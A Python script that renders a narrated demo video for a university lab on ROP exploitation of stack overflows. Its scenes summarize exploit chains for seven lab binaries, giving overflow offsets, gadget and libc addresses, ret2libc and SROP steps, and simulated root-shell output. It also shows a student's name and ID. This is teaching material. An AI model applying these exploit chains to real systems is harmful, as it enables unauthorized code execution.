"""生成实验 2A 演示视频（终端回放 + 中文旁白）。

依赖：Windows SAPI（Microsoft Huihui Desktop）、WSL 中的 ffmpeg。
"""
from __future__ import annotations

import math
import os
import shutil
import subprocess
import wave
from pathlib import Path

from PIL import Image, ImageDraw, ImageFont

ROOT = Path(__file__).resolve().parent.parent
DOCS = ROOT / "docs"
LOGS = DOCS / "logs"
AUDIO = DOCS / "audio"
FRAMES = DOCS / "video_frames"
FONT_UI = "C:/Windows/Fonts/msyh.ttc"
FONT_MONO = "C:/Windows/Fonts/consola.ttf"

W, H = 1280, 720
FPS = 5

SCENES = [
    {
        "title": "实验 2A：基于栈溢出的 ROP 利用",
        "narration": "软件与系统安全实验二A，基于栈溢出的ROP利用。本次演示包含六个基础ROP题目，以及高级ROP中的SROP。",
        "kind": "title",
        "lines": [],
    },
    {
        "title": "实验环境与保护检查",
        "narration": "实验在Ubuntu 22.04的32位兼容环境中进行，使用pwntools、ROPgadget和LIEF。首先检查靶程序的保护。",
        "kind": "term",
        "cmd": "bash src/run_all.sh",
        "lines": [
            "[*] running ret2text ...",
            "RELRO: Partial RELRO   Canary: No   NX: enabled   PIE: No",
            "[*] running ret2shellcode ...",
            "RWX: Has RWX segments (数据段恢复为 RWE)",
            "[*] running ret2syscall ...",
            "[*] running ret2libc1 / ret2libc2 / ret2libc3 ...",
            "[*] running srop ...",
            "[*] all exploits succeeded",
        ],
    },
    {
        "title": "ret2text",
        "narration": "ret2text：main中的gets存在栈溢出。偏移为一百一十二字节，返回地址覆盖为secure中调用system的位置，直接获得shell。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2text.py",
        "lines": [
            "[*] bin/ret2text  Arch: i386  NX enabled  No PIE",
            "[+] payload = 'A'*112 + p32(0x0804863a)",
            "Maybe I will tell you next time !PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "ret2shellcode",
        "narration": "ret2shellcode：程序把输入复制到buf2，并把数据段恢复为可执行。我们把shellcode写入buf2，返回地址覆盖为buf2。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2shellcode.py",
        "lines": [
            "[*] bin/ret2shellcode_rwx  RWX: Has RWX segments",
            "[+] shellcode 44 bytes + 0x90 padding to 112",
            "[+] return -> 0x0804a080 (buf2)",
            "bye bye ~PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "ret2syscall",
        "narration": "ret2syscall：程序没有system。我们用pop eax和pop edx ecx ebx设置execve的参数，再用int 0x80触发系统调用。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2syscall.py",
        "lines": [
            "[*] bin/ret2syscall  static  NX enabled  No PIE",
            "[+] pop eax; ret            = 0x080bb196",
            "[+] pop edx; pop ecx; pop ebx; ret = 0x0806eb90",
            "[+] int 0x80               = 0x08049421",
            "[+] eax=11  ebx='/bin/sh'  ecx=0  edx=0",
            "PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "ret2libc1",
        "narration": "ret2libc1：二进制有system和斜杠bin斜杠sh。按cdecl约定构造system的栈帧，参数位于esp加4。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2libc1.py",
        "lines": [
            "[*] system@plt = 0x08048460",
            "[*] '/bin/sh'  = 0x08048720",
            "[+] payload = 'A'*112 + system + 0xdeadbeef + binsh",
            "PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "ret2libc2",
        "narration": "ret2libc2：二进制删除了斜杠bin斜杠sh。先用gets把它写到bss，再用pop ebx平衡栈，然后调用system。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2libc2.py",
        "lines": [
            "[*] gets@plt = 0x08048460  system@plt = 0x08048490",
            "[*] pop ebx; ret = 0x0804843d  buf2 = 0x0804a080",
            "[+] gets(buf2) -> pop ebx -> system(buf2)",
            "PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "ret2libc3",
        "narration": "ret2libc3：既没有system也没有字符串。先通过puts泄露libc地址，计算基址，再二次溢出调用system。",
        "kind": "term",
        "cmd": "python3 exp/exp_ret2libc3.py",
        "lines": [
            "[+] __libc_start_main = 0xf7da0560",
            "[+] libc base         = 0xf7d7f000",
            "[+] system            = 0xf7dc6cd0",
            "[+] /bin/sh           = 0xf7f380d5",
            "PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "高级 ROP：SROP",
        "narration": "高级ROP选择SROP。smallest只做read和ret。我们先泄露栈地址，再用sigreturn伪造帧，第一次读入第二帧，第二次执行execve获得shell。",
        "kind": "term",
        "cmd": "python3 exp/exp_srop.py",
        "lines": [
            "[*] bin/smallest  x86-64  static  NX  No PIE (0x400000)",
            "[+] start = 0x4000b0  syscall;ret = 0x4000be",
            "[+] leaked stack pointer = 0x7ffd...158b",
            "[+] frame base            = 0x7ffd...1580",
            "[+] rt_sigreturn -> read(0, stack, 0x400)",
            "[+] execve('/bin/sh', NULL, NULL)",
            "PWNED_2A",
            "uid=0(root) gid=0(root) groups=0(root)",
        ],
    },
    {
        "title": "总结",
        "narration": "所有七个利用均已实际打通，输出PWNED。报告包含每题的保护、偏移、利用链，以及SROP四页以上的分析。",
        "kind": "title",
        "lines": [
            "ret2text / ret2shellcode / ret2syscall",
            "ret2libc1 / ret2libc2 / ret2libc3",
            "SROP (smallest)",
            "",
            "全部实测通过：PWNED_2A",
        ],
    },
]


def make_ps1():
    AUDIO.mkdir(parents=True, exist_ok=True)
    lines = [
        "Add-Type -AssemblyName System.Speech",
        "$s = New-Object System.Speech.Synthesis.SpeechSynthesizer",
        "$s.SelectVoice('Microsoft Huihui Desktop')",
        "$s.Rate = 0",
        "$s.Volume = 100",
    ]
    for i, scene in enumerate(SCENES):
        out = (AUDIO / f"scene_{i:02d}.wav").as_posix()
        text = scene["narration"].replace("'", "''")
        lines.append(f"$s.SetOutputToWaveFile('{out}')")
        lines.append(f"$s.Speak('{text}')")
    lines.append("$s.Dispose()")
    script = DOCS / "tts.ps1"
    script.write_text("\n".join(lines), encoding="utf-8-sig")
    return script


def wav_duration(path: Path) -> float:
    with wave.open(str(path), "rb") as handle:
        return handle.getnframes() / float(handle.getframerate())


def concat_wavs(paths: list[Path], out: Path):
    with wave.open(str(paths[0]), "rb") as first:
        params = first.getparams()
    with wave.open(str(out), "wb") as dst:
        dst.setparams(params)
        for path in paths:
            with wave.open(str(path), "rb") as src:
                dst.writeframes(src.readframes(src.getnframes()))


def wrap_cn(text: str, width: int) -> list[str]:
    result, line = [], ""
    for ch in text:
        if ch == "\n":
            result.append(line)
            line = ""
            continue
        line += ch
        if len(line) >= width:
            result.append(line)
            line = ""
    if line:
        result.append(line)
    return result[:2]


def draw_title(draw, scene):
    draw.rectangle([0, 0, W, H], fill="#0f172a")
    title_font = ImageFont.truetype(FONT_UI, 52)
    sub_font = ImageFont.truetype(FONT_UI, 26)
    draw.text((W // 2, 250), scene["title"], font=title_font, fill="#f8fafc", anchor="mm")
    y = 350
    for line in scene.get("lines", []):
        draw.text((W // 2, y), line, font=sub_font, fill="#93c5fd", anchor="mm")
        y += 44
    draw.text((W // 2, 640), "尹京鹏  202628015059026  中国科学院大学",
              font=ImageFont.truetype(FONT_UI, 20), fill="#94a3b8", anchor="mm")


def draw_terminal(draw, scene, visible: int):
    draw.rectangle([0, 0, W, H], fill="#1e1e1e")
    draw.rectangle([0, 0, W, 46], fill="#323233")
    for i, color in enumerate(["#ff5f56", "#ffbd2e", "#27c93f"]):
        draw.ellipse([18 + i * 26, 16, 34 + i * 26, 32], fill=color)
    draw.text((120, 12), scene["title"] + " — bash", font=ImageFont.truetype(FONT_MONO, 20),
              fill="#e5e7eb")
    mono = ImageFont.truetype(FONT_MONO, 21)
    y = 76
    draw.text((36, y), "$ " + scene["cmd"], font=mono, fill="#4ade80")
    y += 40
    for i, line in enumerate(scene["lines"][:visible]):
        color = "#d4d4d4"
        if "PWNED" in line or "uid=" in line:
            color = "#4ade80"
        elif line.startswith("[+]"):
            color = "#93c5fd"
        elif line.startswith("[*]"):
            color = "#fbbf24"
        draw.text((36, y), line, font=mono, fill=color)
        y += 32
    # narration caption
    draw.rectangle([0, H - 108, W, H], fill="#111827")
    cap_font = ImageFont.truetype(FONT_UI, 21)
    y = H - 92
    for line in wrap_cn(scene["narration"], 44):
        draw.text((36, y), line, font=cap_font, fill="#e5e7eb")
        y += 32


def render_frames(durations: list[float]):
    if FRAMES.exists():
        shutil.rmtree(FRAMES)
    FRAMES.mkdir(parents=True)
    index = 0
    for scene, duration in zip(SCENES, durations):
        frames = max(int(math.ceil(duration * FPS)), FPS)
        for k in range(frames):
            img = Image.new("RGB", (W, H), "#1e1e1e")
            draw = ImageDraw.Draw(img)
            if scene["kind"] == "title":
                draw_title(draw, scene)
            else:
                progress = min(1.0, (k / max(frames - 1, 1)) / 0.65)
                visible = int(math.ceil(progress * len(scene["lines"]))) if scene["lines"] else 0
                draw_terminal(draw, scene, visible)
            img.save(FRAMES / f"frame_{index:05d}.png")
            index += 1
    return index


def main():
    script = make_ps1()
    subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass",
                    "-File", str(script)], check=True)
    wavs = [AUDIO / f"scene_{i:02d}.wav" for i in range(len(SCENES))]
    durations = [wav_duration(p) + 0.8 for p in wavs]
    total = sum(durations)
    print("total seconds:", round(total, 1))
    concat_wavs(wavs, DOCS / "narration.wav")
    count = render_frames(durations)
    print("frames:", count)
    # 用 WSL 中的 ffmpeg 编码
    cmd = (
        "cd '/mnt/g/国科大课程/软件系统安全/ex2a/docs' && "
        f"ffmpeg -y -framerate {FPS} -i video_frames/frame_%05d.png "
        "-i narration.wav -c:v libx264 -preset fast -crf 23 -pix_fmt yuv420p "
        "-c:a aac -b:a 128k -shortest 演示视频.mp4"
    )
    subprocess.run(["wsl", "-d", "Ubuntu-22.04", "--", "bash", "-lc", cmd], check=True)
    print("video written:", DOCS / "演示视频.mp4")


if __name__ == "__main__":
    main()
